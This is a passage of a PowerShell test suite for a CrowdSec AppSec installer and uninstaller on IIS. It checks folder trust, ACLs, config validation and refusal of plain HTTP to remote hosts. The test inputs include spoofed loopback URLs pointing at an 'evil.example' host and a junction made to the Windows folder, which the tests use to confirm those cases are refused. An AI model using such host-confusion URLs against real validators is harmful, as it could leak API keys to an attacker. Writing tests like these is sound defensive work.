    $ma = Get-Acl -LiteralPath $mine; $ma.SetOwner([Security.Principal.WindowsIdentity]::GetCurrent().User); Set-Acl -LiteralPath $mine -AclObject $ma
    cmd /c "mklink /J `"$j`" `"$env:windir`"" | Out-Null
    $got = @((Test-TrustedFolder $env:windir), (Test-TrustedFolder $j), (Test-TrustedFolder (Join-Path $tmp 'none')), (Test-TrustedFolder $PSCommandPath), (Test-TrustedFolder $mine))
    if ((Test-Path -LiteralPath $j) -and ($got -join ',') -eq 'True,False,False,False,False') { 'ok   uninstall.ps1 Test-TrustedFolder refuses links, files, missing and user-owned folders' }
    else { $fail++; "FAIL uninstall.ps1 Test-TrustedFolder (windir, junction, missing, file, user-owned): $($got -join ',')" }
    cmd /c "rmdir `"$j`"" | Out-Null
    Remove-Item -LiteralPath $tmp, $mine
}
# One anchor holds the folder in place from that check until the last delete and Set-Acl in it.
$uFn = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Open-FolderAnchor' }, $true)
$uOpen = $uText.IndexOf('$anchor = Open-FolderAnchor $ConfigDir'); $uClose = $uText.IndexOf('$anchor.Dispose()')
if ($uFn -and $uFn.Extent.Text -ceq $fns['Open-FolderAnchor'].Extent.Text -and $uOpen -gt 0 -and $uOpen -lt $uText.IndexOf('$regs = @(') -and
    $uClose -eq $uText.LastIndexOf('$anchor.Dispose()') -and $uClose -gt $uText.IndexOf('[IO.File]::Delete($ConfigPath)') -and $uClose -gt $uText.IndexOf('Set-Acl -LiteralPath $ConfigPath')) { 'ok   uninstall.ps1 anchors the bouncers folder from its check to the last step in it' }
else { $fail++; 'FAIL uninstall.ps1 must hold install.ps1''s Open-FolderAnchor on $ConfigDir while it lists, deletes and re-ACLs there' }
if ($uText -match '\$regs = @\(if \(\$cfgDirOk\) \{ Get-ChildItem' -and $uText -match '(?m)^    if \(\$cfgDirOk\) \{[^\r\n]*\r?\n(?:[^\r\n]*\r?\n){0,2}[^\r\n]*Get-Item -LiteralPath \$ConfigPath') {
    'ok   uninstall.ps1 deletes in the config folder only after Test-TrustedFolder'
} else { $fail++; 'FAIL uninstall.ps1 must guard the .reg and config deletes with $cfgDirOk' }
# -RemoveConfig keeps the config while the module is registered (a user could plant one), and deletes only a regular file
# (Remove-Item on a user-made folder there ends a non-interactive run before the bouncer delete).
$rc = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$RemoveConfig -and $registered' }, $true)
if (-not $rc) { $fail++; 'FAIL uninstall.ps1: the -RemoveConfig block must start with if ($RemoveConfig -and $registered)' }
else {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "rc-$([guid]::NewGuid())"
    New-Item -ItemType Directory $tmp | Out-Null
    $CrowdsecRoot = Join-Path $tmp 'none'; $KeepCrowdsecAcl = $false
    $got = foreach ($case in 'registered', 'dir', 'file') {
        $ConfigPath = Join-Path $tmp "$case.yaml"; $Cscli = Join-Path $tmp 'none.exe'; $RemoveConfig = $true; $cfgDirOk = $true
        $registered = $case -eq 'registered'; $left = @()
        if ($case -eq 'dir') { New-Item -ItemType Directory $ConfigPath | Out-Null; Set-Content (Join-Path $ConfigPath 'x') 'x' }
        else { Set-Content $ConfigPath 'api_key: x' }
        try { $l = & { $ErrorActionPreference = 'Stop'; . ([scriptblock]::Create($rc.Extent.Text)) 6>$null; $left }; $r = 'ran' } catch { $l = @(); $r = "threw: $_" }
        $why = if ($l -match 'still registered') { 'kept' } elseif ($l -match 'not a regular file') { 'notfile' } else { 'none' }
        "$case=$r,$(Test-Path -LiteralPath $ConfigPath),$why"
    }
    if (($got -join ';') -eq 'registered=ran,True,kept;dir=ran,True,notfile;file=ran,False,none') { 'ok   uninstall.ps1 -RemoveConfig keeps a registered module''s config and deletes only a regular file' }
    else { $fail++; "FAIL uninstall.ps1 -RemoveConfig (case=ran/threw,config still there): $($got -join ';')" }
    # The bouncer is reported as removed only when cscli deleted it: the key may be another bouncer's or another server's, and still work.
    $CmdExe = Join-Path ([Environment]::SystemDirectory) 'cmd.exe'; $Cscli = Join-Path $tmp 'cscli.cmd'; $registered = $false; $cfgDirOk = $true
    Set-Content -LiteralPath $Cscli -Encoding Ascii '@if "%2"=="delete" exit /b %STUB%', '@echo [{"name":"fw"}]'
    $local = "appsec_url: http://127.0.0.1:7422/`r`napi_key: s3cr3t"
    $got = foreach ($c in @('deleted', 0, $local), @('no such name', 1, $local), @('rerun, config gone', 1, $null), @('remote', 0, "appsec_url: 'https://waf.example:7422/'`r`napi_key: s3cr3t"),
        @('last url counts', 0, "appsec_url: http://10.0.0.5/`r`nAppsec_Url : http://localhost:7422/")) {
        $env:STUB = $c[1]; $left = @(); $ConfigPath = Join-Path $tmp 'k.yaml'
        if ($c[2]) { Set-Content -LiteralPath $ConfigPath $c[2] }
        $o = @(. ([scriptblock]::Create($rc.Extent.Text)) 3>&1 6>&1 | ForEach-Object { if ($_ -is [System.Management.Automation.WarningRecord]) { 'WARN ' }; "$_" }) -join ''
        "$($c[0])=$(if ($o -match 'Removed CrowdSec bouncer') { 'removed' }),$(if ($o -match 'WARN .*still works') { 'warned' }),$($left.Count)$(if ($o -match 's3cr3t') { ' KEY SHOWN' })"
    }
    Remove-Item Env:\STUB
    if (($got -join ';') -eq 'deleted=removed,,0;no such name=,warned,0;rerun, config gone=,,0;remote=removed,warned,0;last url counts=removed,,0') { 'ok   uninstall.ps1 -RemoveConfig says when the config''s key may still work' }
    else { $fail++; "FAIL uninstall.ps1 -RemoveConfig (case=removed,warned,left): $($got -join ';')" }
    # cscli takes settings from CrowdSec's folders (another database, say): not run, and the key reported, when others can change files there.
    $env:STUB = 0
    $got = foreach ($c in 'x (S-1-5-32-545)', $null) {
        $left = @(); $ConfigPath = Join-Path $tmp 'k.yaml'; Set-Content -LiteralPath $ConfigPath 'appsec_url: https://waf.example/'
        $o = & { function Get-UntrustedItem { $c }; . ([scriptblock]::Create($rc.Extent.Text)) 3>&1 6>&1; "LEFT $left" } | Out-String -Width 4096
        "$([int]($o -match 'Removed CrowdSec bouncer'))$([int]($o -match 'LEFT .*issued to, if another.*key still works[\s\S]*x \(S-1-5-32-545\)'))$([int]($o -match 'another server'))$([int](Test-Path $ConfigPath))"
    }
    Remove-Item Env:\STUB
    $uUn = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Get-UntrustedItem' }, $true)
    $uLock = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Lock-CrowdsecFolder' }, $true)
    if (($got -join ',') -eq '0110,1010' -and $uUn -and $uUn.Extent.Text -ceq $fns['Get-UntrustedItem'].Extent.Text -and $uLock -and $uLock.Extent.Text -ceq $fns['Lock-CrowdsecFolder'].Extent.Text -and
        $uText -match '(?m)^\$CrowdsecRoot = Join-Path \$ProgramData ''CrowdSec''') { 'ok   uninstall.ps1 -RemoveConfig does not run cscli with files others can change' }
    else { $fail++; "FAIL uninstall.ps1 -RemoveConfig with untrusted CrowdSec files, and without (removed, key reported, remote warning, config there): $($got -join ',')" }
    # Without -RemoveConfig: a config others could change or replace is reported, not given the clean ACL install.ps1 would trust.
    $keepBlk = $rc.ElseClause.Extent.Text
    $me = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
    $Fsutil = Join-Path ([Environment]::SystemDirectory) 'fsutil.exe'; $trustedWas = $trusted
    $got = foreach ($c in @('clean', $null, $null), @('file', 'S-1-5-32-545', $null), @('folder', $null, 'S-1-5-11'), @('own', $null, $null)) {
        $ConfigDir = Join-Path $tmp $c[0]; $ConfigPath = Join-Path $ConfigDir 'c.yaml'; $left = @(); $script:reAcl = 0
        New-Item -ItemType Directory $ConfigDir | Out-Null; Set-Content -LiteralPath $ConfigPath 'api_key: x'
        foreach ($p in $ConfigDir, $ConfigPath) {
            $isDir = $p -eq $ConfigDir; $inh = if ($isDir) { 'ContainerInherit, ObjectInherit' } else { 'None' }
            # From scratch, not Get-Acl: where TEMP passes no entries on, a new file has explicit ones (SYSTEM), which survive the protection.
            $a = New-Object "Security.AccessControl.$(if ($isDir) { 'Directory' } else { 'File' })Security"; $a.SetAccessRuleProtection($true, $false)
            foreach ($e in @($me, 'FullControl'), @('S-1-5-32-568', 'ReadAndExecute')) { $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]$e[0], $e[1], $inh, 'None', 'Allow'))) }
            if ($isDir) {  # as ProgramData's default: users may add files, their creator owns them
                $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]'S-1-5-32-545', 'WriteData, AppendData, WriteAttributes', 'ContainerInherit', 'None', 'Allow')))
                $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]'S-1-3-0', 'FullControl', 'ContainerInherit, ObjectInherit', 'InheritOnly', 'Allow')))
                if ($c[2]) { $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]$c[2], 'DeleteSubdirectoriesAndFiles', 'Allow'))) }
            } elseif ($c[1]) { $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]$c[1], 'AppendData', 'Allow'))) }
            Set-Acl -LiteralPath $p -AclObject $a
        }
        $trusted = if ($c[0] -eq 'own') { @('S-1-0-0') } else { @('S-1-5-32-544', $me) }
        & { function Set-Acl { $script:reAcl++ }; . ([scriptblock]::Create("if (`$true) $keepBlk")) 6>$null; $script:keptLeft = $left -join ' ' }
        "$($c[0])=$script:reAcl,$(if ($script:keptLeft -match 'S-1-5-32-545|S-1-5-11') { 'writers' } elseif ($script:keptLeft -match 'owner') { 'owner' } else { $script:keptLeft })"
    }
    $trusted = $trustedWas
    if (($got -join ';') -eq 'clean=1,;file=0,writers;folder=0,writers;own=0,owner') { 'ok   uninstall.ps1 reports a kept config others could change instead of re-ACLing it' }
    else { $fail++; "FAIL uninstall.ps1 kept config (case=ACL set,reported): $($got -join ';')" }
    Remove-Item -LiteralPath $tmp -Recurse -Force
}
# While the module is registered uninstall.ps1 keeps the task and Event Log keys (else its events go to the readable
# Application log) and the restore sources an incomplete install rollback names (.bak DLLs, config backups, key exports).
$evIf = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$registered' -and
    $n.ElseClause -and $n.ElseClause.Extent.Text -match 'Unregister-ScheduledTask' -and $n.ElseClause.Extent.Text -match 'Services\\EventLog' }, $true)
if ($evIf -and ([regex]::Matches($uText, 'Unregister-ScheduledTask|Services\\EventLog')).Count -eq 2) { 'ok   uninstall.ps1 keeps the task and Event Log keys while the module is registered' }
else { $fail++; 'FAIL uninstall.ps1: remove the scheduled task and Event Log keys only in the else of if ($registered)' }
$keepIf = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$registered' -and
    $n.Clauses[0].Item2.Extent.Text -match '\$paths = @\(\); \$regs = @\(\)' }, $true)
if (-not $keepIf -or $keepIf.Extent.StartOffset -lt $uText.IndexOf('$paths = @($InstallDir)') -or $keepIf.Extent.StartOffset -gt $uText.IndexOf('foreach ($p in $paths)')) {
    $fail++; 'FAIL uninstall.ps1: clear $paths and $regs when $registered, between building them and the deletes'
} else {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "kp-$([guid]::NewGuid())"
    New-Item -ItemType Directory $tmp | Out-Null
    Set-Content (Join-Path $tmp 'a.dll.bak') 'x'; Set-Content (Join-Path $tmp 'e.reg') 'x'
    $got = foreach ($r in $true, $false) {
        $registered = $r; $left = @(); $paths = @((Join-Path $tmp 'a.dll.bak'), (Join-Path $tmp 'gone')); $regs = @(Join-Path $tmp 'e.reg')
        . ([scriptblock]::Create($keepIf.Extent.Text))
        "$r=$($paths.Count),$($regs.Count),$(@($left | Where-Object { $_ -match 'kept: the module is still registered' }).Count)"
    }
    if (($got -join ';') -eq 'True=0,0,2;False=2,1,0') { 'ok   uninstall.ps1 keeps .bak DLLs, config backups and key exports while the module is registered' }
    else { $fail++; "FAIL uninstall.ps1 keep-while-registered (registered=paths,regs,kept): $($got -join ';')" }
    Remove-Item -LiteralPath $tmp -Recurse -Force
}
# install.ps1's rollback leaves the new DLLs in place when the IIS config could not be restored: the registration still names them.
$dllIf = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses.Count -eq 2 -and
    $n.Clauses[0].Item1.Extent.Text -eq '$dllsTouched -and -not $configRestored' -and $n.Clauses[1].Item1.Extent.Text -eq '$dllsTouched' }, $true)
$rmDst = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.Extent.Text -match '^Remove-Item -LiteralPath \$t\.dst' }, $true)
$cpBak = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.Extent.Text -match '^Copy-Item -LiteralPath \$t\.bak' }, $true)
$inElse = { param($c) $c -and $dllIf -and $c.Extent.StartOffset -gt $dllIf.Clauses[1].Item2.Extent.StartOffset -and $c.Extent.EndOffset -lt $dllIf.Clauses[1].Item2.Extent.EndOffset }
if ((& $inElse $rmDst) -and (& $inElse $cpBak) -and $iText -match 'catch \{ \$configRestored = \$false' -and $restore.Count -eq 1 -and $restore[0].Extent.StartOffset -lt $dllIf.Extent.StartOffset) {
    'ok   install.ps1 rollback keeps the new DLLs when the IIS config restore failed'
} else { $fail++; 'FAIL install.ps1: the rollback may replace or delete the DLLs only when the IIS config was restored ($configRestored)' }
# Same for the Event Log keys, config and bouncer: a still-registered module needs them.
$evKeepIf = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '-not $configRestored' }, $true)
$undo = foreach ($v in 'evTouched', 'configTouched', 'bouncerAdded') {
    @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Extent.StartOffset -gt $evKeepIf.Extent.EndOffset -and
        $n.Clauses[0].Item1.Extent.Text -match "^\`$$v\b" }, $true) | ForEach-Object { $_.Clauses[0].Item1.Extent.Text })
}
if ($dllIf -and $evKeepIf -and $evKeepIf.Extent.StartOffset -gt $dllIf.Extent.StartOffset -and $evKeepIf.Extent.Text -match '\$why' -and
    ($undo -join ';') -eq '$evTouched -and $configRestored;$configTouched -and $configRestored;$bouncerAdded -and $configRestored') {
    'ok   install.ps1 rollback keeps Event Log keys, config and bouncer when the IIS config restore failed'
} else { $fail++; "FAIL install.ps1: undo Event Log keys, config and bouncer only when `$configRestored (got: $($undo -join ';'))" }

# 9. The config check: each line ParseConfig (logic.cpp) would skip is named by number, and no text of it that may be a key.
$rulesAst = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq '$ConfigRules' }, $true)
if (-not $rulesAst) { $fail++; 'FAIL install.ps1: $ConfigRules not found' }
else {
    . ([scriptblock]::Create($rulesAst.Extent.Text))
    $good = 'appsec_routines: 0', 'appsec_routines: 1024', 'appsec_url: HTTPS://h/', 'APPSEC_TIMEOUT_MS: 60000', 'appsec_failure_action: Ban', "log_only: 'yes'  # c", 'max_body_bytes: 0', 'body_limit_action: block',
        'log_query: none', 'trusted_proxies: 10.0.0.0/8, 192.0.2.10,, 2001:db8::/32, ::1', 'trusted_proxies:', 'client_ip_header: X-Forwarded-For', 'max_concurrent_bodies: 1000',
        'max_concurrent_bodies_per_client: 1', 'override: site=Default Web Site; path=/api/upload; log_only=true', 'override: path=/a; off=1;', 'override: "SITE=a#b; allow=charset, form_copy"',
        'override: site=x; max_body_bytes=0; body_limit_action=pass; appsec_failure_action=passthrough', '  # comment', ''
    $badLines = 'appsec_routines: 1025', 'appsec_routines: -1', 'appsec_routines:', 'appsec_url: ftp://h/', 'appsec_url: http://h:99999/', 'appsec_url: http://[/', 'appsec_url: http:///', 'override: site=a; allow=; log_only=true', 'override: path=/a; log_only=true; allow=,', 'appsec_timeout_ms: 9', 'appsec_timeout_ms: 1e3', 'appsec_failure_action: block', 'log_only: on', 'log_only: "true', 'max_body_bytes: 16777217',
        'max_body_bytes: 0000000001', 'body_limit_action: ban', 'log_query: all', 'trusted_proxies: 10.1/16', 'trusted_proxies: 10.0.0.0/33', 'trusted_proxies: 010.0.0.1', 'trusted_proxies: 1.2.3.4.',
        'trusted_proxies: 10.0.0.1 10.0.0.2', 'trusted_proxies: ::1/129', 'trusted_proxies: [::1]', 'client_ip_header: X Real', 'client_ip_header:', 'max_concurrent_bodies: 0',
        'max_concurrent_bodies_per_client: 1001', 'override: log_only=true', 'override: site=a', 'override: site=a; off', 'override: site=; off=true', 'override: path=api; off=true',
        'override: site=a; allow=', 'override: site=a; allow=all', 'override: site=a; api_key=x', 'override: site=a; max_body_bytes=x', 'override: site=a; site=b; off=true', 'api_key: k2', 'log_onyl: true', 'no colon', "log_$([char]0x17F)nly: true"
    $wrong = @(foreach ($l in $good) { $p = @(Get-ConfigProblem "api_key: k1`r`n$l"); if ($p) { "$l -> $p" } }) +
        @(foreach ($l in $badLines) { $p = @(Get-ConfigProblem "api_key: k1`r`n$l"); if ($p.Count -ne 1 -or $p[0] -notmatch '^line 2: ') { "$l -> '$p'" } })
    if (-not $wrong) { "ok   Get-ConfigProblem: $($good.Count) valid and $($badLines.Count) bad lines" } else { $fail++; "FAIL Get-ConfigProblem: $($wrong -join ' ;; ')" }
    $p = @(Get-ConfigProblem "api_key: s3cr3t key`napi_key = s3cr3t`napi_key=s3cr3t:x`napi_key: 's3cr3t")
    if ($p.Count -eq 4 -and "$p" -notmatch 's3cr3t' -and @(Get-ConfigProblem 'log_only: true').Count -eq 1) { 'ok   Get-ConfigProblem reports a bad or missing api_key without its text' } else { $fail++; "FAIL Get-ConfigProblem on api_key lines: $($p -join ' ;; ')" }
    # No cmdlet at all in the functions that read config text: Module Logging records what a cmdlet is given.
    $cmdlets = @(foreach ($f in 'Get-ConfigValue', 'ConvertTo-AsciiLower', 'Test-Cidr', 'Test-ConfigSetting', 'Get-ConfigProblem', 'Get-KeptConfigText') {
        $fns[$f].FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true) | Where-Object { -not $fns[$_.GetCommandName()] } | ForEach-Object { "$f $($_.Extent.Text)" } })
    if (-not $cmdlets) { 'ok   install.ps1 config checks run no cmdlet on config text' } else { $fail++; "FAIL install.ps1 config checks run cmdlets: $($cmdlets -join ' ;; ')" }
    # The template for a new config: valid, its commented examples too, and fail closed.
    $tpl = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.ExpandableStringExpressionAst] -and $n.Value -match '(?m)^api_key: \$key' }, $true))
    $sets = @($top | Where-Object { $_.Extent.Text -match '^\$(logOnly|bodyLimit) = if ' } | ForEach-Object { $_.Extent.Text }) -join "`n"
    foreach ($c in @($false, 'true', 'log'), @($true, 'false', 'block')) {
    $AppsecUrl = 'http://127.0.0.1:7422/'; $key = 'k1'; $routines = 8; $Enforce = $c[0]; $logOnly = $bodyLimit = $null; . ([scriptblock]::Create($sets))
    $text = if ($tpl.Count -eq 1) { & ([scriptblock]::Create($tpl[0].Extent.Text)) }
    $examples = $text -replace '(?m)^# (trusted_proxies|client_ip_header|override):', '$1:'
    $got = @(foreach ($k in 'appsec_url', 'api_key', 'appsec_timeout_ms', 'appsec_failure_action', 'log_only', 'max_body_bytes', 'body_limit_action', 'log_query', 'appsec_routines', 'override') { @(Get-ConfigValue $text $k) -join ',' }) -join '|'
    $p = @(Get-ConfigProblem $text) + @(Get-ConfigProblem $examples)
    $ov = @(Get-ConfigValue $examples 'override') -join '|'
    if ($got -ceq "http://127.0.0.1:7422/|k1|200|ban|$($c[1])|65536|$($c[2])|names|8|" -and -not $p -and $ov -match 'path=/[^|]*max_body_bytes=\d{6,}' -and $ov -match 'path=/[^|]*body_limit_action=log' -and
        $text -match '(?m)^#.*block when you set log_only: false' -and @(Get-ConfigValue $examples 'trusted_proxies').Count -eq 1) { "ok   install.ps1 config template (-Enforce:$Enforce) and its commented examples are valid" }
    else { $fail++; "FAIL install.ps1 config template (-Enforce:$Enforce): $got; $($p -join ' ;; ')" }
    }
}
# -Enforce on a kept config: not changed, but one that lets a longer body through uninspected is reported.
$limIf = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -match '^\$Enforce -and .*body_limit_action' }, $true)
$got = if ($limIf) { foreach ($c in @($true, 'a: b'), @($true, 'body_limit_action: log'), @($true, 'Body_Limit_Action: "pass" # x'), @($true, 'body_limit_action: Block # x'), @($true, '# body_limit_action: block'), @($false, 'body_limit_action: log')) {
    $Enforce = $c[0]; $prevText = "api_key: k`r`n$($c[1])`r`n"; [int]((. ([scriptblock]::Create($limIf.Extent.Text)) 3>&1 | Out-String -Width 4096) -match 'body_limit_action is not block') } }
if (($got -join '') -eq '111010' -and $limIf.Extent.EndOffset -lt $txStart) { 'ok   install.ps1 -Enforce warns about a kept config whose body_limit_action is not block' }
else { $fail++; "FAIL install.ps1 -Enforce with a kept body_limit_action (missing, log, pass, block, commented, no -Enforce): $($got -join '')" }
# -ValidateConfig: ends before anything is changed (or IIS and CrowdSec are looked for), 0 or 1. A kept config gets the same check.
$valIf = $top | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -eq '$ValidateConfig' }
$firstChange = @($cmds | Where-Object { $_.GetCommandName() -in 'New-Item', 'Set-LockedAcl', 'Remove-Item', 'Set-Acl' -and -not ($_.Extent.StartOffset -gt $lockFn.Extent.StartOffset -and $_.Extent.EndOffset -lt $lockFn.Extent.EndOffset) } | ForEach-Object { $_.Extent.StartOffset } | Sort-Object)[0]
$tmp = Join-Path ([IO.Path]::GetTempPath()) "vc-$([guid]::NewGuid())"
New-Item -ItemType Directory $tmp | Out-Null
$got = if ($valIf) {
    $defs = ($fns.Values | ForEach-Object { $_.Extent.Text }) + $rulesAst.Extent.Text
    foreach ($c in "api_key: k1`r`nlog_only: true`r`n", "api_key: k1`r`nlog_onyl: true`r`n", $null) {
        if ($null -eq $c) { Remove-Item "$tmp\c.yaml" } else { [IO.File]::WriteAllText("$tmp\c.yaml", $c) }
        Set-Content "$tmp\v.ps1" (@("`$ErrorActionPreference = 'Stop'; `$ValidateConfig = `$true; `$ConfigPath = '$tmp\c.yaml'") + $defs + $valIf.Extent.Text + 'exit 9')
        $out = & (Get-Process -Id $PID).Path -NoProfile -ExecutionPolicy Bypass -File "$tmp\v.ps1" *>&1 | Out-String
        "$LASTEXITCODE$(if ($out -match 'line 2: unknown key .log_onyl') { 'n' })"
    }
}
Remove-Item -LiteralPath $tmp -Recurse
if (($got -join ',') -eq '0,1n,1' -and $valIf.Extent.EndOffset -lt $firstChange -and $valIf.Extent.EndOffset -lt $iText.IndexOf('IIS is not installed')) { 'ok   install.ps1 -ValidateConfig exits 0 or 1 before anything changes' }
else { $fail++; "FAIL install.ps1 -ValidateConfig (valid, bad line, no file): $($got -join ',')" }
$keptAt = $iText.IndexOf('$bad = @(Get-ConfigProblem $prevText)')
if ($keptAt -gt 0 -and $keptAt -lt $txStart -and $iText.Substring($keptAt, 120) -match 'if \(\$bad\) \{ throw ') { 'ok   install.ps1 refuses a kept config with bad lines before the transaction' }
else { $fail++; 'FAIL install.ps1 must throw on Get-ConfigProblem of a kept config before the transaction' }
# A new config may not send the key in clear text to another host unless asked to.
$urls = 'http://127.0.0.1:7422/', 'http://127.9.9.9/', 'http://[::1]:7422/', 'http://LocalHost:7422/', 'http://10.0.0.5:7422/', 'http://127.0.0.1@evil.example/', 'http://127.0.0.1.evil.example/',
    'http://localhost.evil.example/', "http://$env:COMPUTERNAME/", 'http://[2001:db8::1]/', 'http://[/'
$got = @($urls | ForEach-Object { [int](Test-LoopbackUrl $_) }) -join ''
$httpIf = $top | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -match '^\$insecureUrl -and ' -and $_.Clauses[0].Item2.Extent.Text -match '^\{\s*throw ' }
$httpSet = $top | Where-Object { $_.Extent.Text -match '^\$insecureUrl = ' }
$ref = if ($httpIf) { foreach ($c in @('http://10.0.0.5/', $false, 'none'), @('http://10.0.0.5/', $true, 'none'), @('http://10.0.0.5/', $false, $PSCommandPath), @('https://10.0.0.5/', $false, 'none'), @('http://127.0.0.1/', $false, 'none')) {
    $AppsecUrl = $c[0]; $AllowInsecureAppsecUrl = $c[1]; $ConfigPath = Join-Path $PSScriptRoot $c[2]; if ($c[2] -ne 'none') { $ConfigPath = $c[2] }
    . ([scriptblock]::Create($httpSet.Extent.Text)); [int][bool](& ([scriptblock]::Create($httpIf.Clauses[0].Item1.Extent.Text))) } }
if ($got -eq '11110000000' -and ($ref -join '') -eq '10000' -and $httpIf.Extent.EndOffset -lt $firstChange) { 'ok   install.ps1 refuses plain http to another host for a new config' }
else { $fail++; "FAIL install.ps1 plain-http check: loopback $got, refused $($ref -join '')" }
# Again where the new config is decided: something a user planted at its path could be gone by then, with the first refusal skipped.
$keptIf = $top | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -eq '$configExisted' }
$got = if ($httpSet -and $keptIf -and $keptIf.Clauses.Count -eq 2) { foreach ($c in @('http://10.0.0.5/', $false), @('http://10.0.0.5/', $true), @('https://10.0.0.5/', $false), @('http://127.0.0.1/', $false)) {
    $AppsecUrl = $c[0]; $AllowInsecureAppsecUrl = $c[1]; $configExisted = $false; $insecureText = 'refused'; . ([scriptblock]::Create($httpSet.Extent.Text))
    try { . ([scriptblock]::Create($keptIf.Extent.Text)); 0 } catch { [int]("$_" -eq 'refused') } } }
if (($got -join '') -eq '1000') { 'ok   install.ps1 refuses plain http again when it decides to write a new config' } else { $fail++; "FAIL install.ps1 must refuse plain http where `$configExisted is final: $($got -join '')" }
# A relative -SourceDir means the shell's location, not the folder powershell.exe was started in (where a user may have put DLLs).
$srcSet = $top | Where-Object { $_ -is [System.Management.Automation.Language.AssignmentStatementAst] -and $_.Left.Extent.Text -eq '$SourceDir' }
$tmp = Join-Path ([IO.Path]::GetTempPath()) "sd-$([guid]::NewGuid())"
New-Item -ItemType Directory "$tmp\here\out", "$tmp\start\out" | Out-Null
$oldCd = [Environment]::CurrentDirectory
Push-Location "$tmp\here"
try {
    [Environment]::CurrentDirectory = "$tmp\start"
    $got = foreach ($SourceDir in '.\out', 'out', "$tmp\here\scripts\..\out") { if ($srcSet) { . ([scriptblock]::Create($srcSet.Extent.Text)) }; $SourceDir }
} finally { [Environment]::CurrentDirectory = $oldCd; Pop-Location; Remove-Item -LiteralPath $tmp -Recurse }
if (@($got | Where-Object { $_ -eq "$tmp\here\out" }).Count -eq 3 -and $srcSet.Extent.EndOffset -lt $iText.IndexOf('Join-Path $SourceDir')) { 'ok   install.ps1 resolves -SourceDir once, from the shell''s location' }
else { $fail++; "FAIL install.ps1 -SourceDir in $tmp\here: $($got -join ', ')" }
# No local CrowdSec needed only for an AppSec that is not the local service (another server, https, or -AllowOtherAppsecProcess: Docker, WSL), with a key
# (given, or in a kept config) and without the hub task.
$need = $top | Where-Object { $_.Extent.Text -match '^\$needCrowdsec = ' }
$got = if ($need) { foreach ($c in @('k', $true, 'https://waf/', $false), @('', $true, 'https://waf/', $false), @('k', $false, 'https://waf/', $false), @('k', $true, 'http://127.0.0.1:7422/', $false), @('', $true, 'https://waf/', $true),
        @('k', $true, 'http://127.0.0.1:7422/', $false, $true), @('', $true, 'http://127.0.0.1:7422/', $true, $true), @('k', $false, 'http://127.0.0.1:7422/', $false, $true),
        @('', $true, 'http://127.0.0.1:7422/', $false, $true), @('k', $true, 'HTTPS://localhost:7422/', $false)) {
    $ApiKeyFile = $c[0]; $NoHubTask = $c[1]; $url = $c[2]; $haveConfig = $c[3]; $AllowOtherAppsecProcess = [bool]$c[4]; . ([scriptblock]::Create($need.Extent.Text)); [int]$needCrowdsec } }
if (($got -join '') -eq '0111000110') { 'ok   install.ps1 needs no local CrowdSec for a remote, https or Docker AppSec with a key and -NoHubTask' } else { $fail++; "FAIL install.ps1 `$needCrowdsec: $($got -join '')" }
# Exit codes, from the last statements: 0 only for AppSec's 200, 1 for a rejected key, 3 for anything else.
$tail = @($top | Where-Object { $_.Extent.StartOffset -gt $iText.IndexOf('$code = Get-AppsecStatus $AppsecUrl $key') } | ForEach-Object { $_.Extent.Text }) -join "`n"
$tmp = [IO.Path]::GetTempFileName() + '.ps1'
$got = foreach ($c in 200, 401, 0, 403, 500) {
    Set-Content $tmp "`$code = $c; `$AppsecUrl = 'u'; `$ConfigPath = 'c'`n$tail`nexit 9"
    & (Get-Process -Id $PID).Path -NoProfile -ExecutionPolicy Bypass -File $tmp *>&1 | Out-Null
    $LASTEXITCODE
}
Remove-Item $tmp, ($tmp -replace '\.ps1$', '')
if (($got -join ',') -eq '0,1,3,3,3') { 'ok   install.ps1 exits 0 only when AppSec answers 200' } else { $fail++; "FAIL install.ps1 exit codes for 200, 401, none, 403, 500: $($got -join ',')" }
# -NoHubTask: nothing registered, and our old task removed as the transaction's last step, so an earlier failure keeps it.
$nh = $tx.Body.Statements | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -eq '$NoHubTask' }
$last2 = @($tx.Body.Statements)[-2..-1]
$got = if ($nh) { foreach ($c in @($true, $true), @($true, $false), @($false, $true)) {
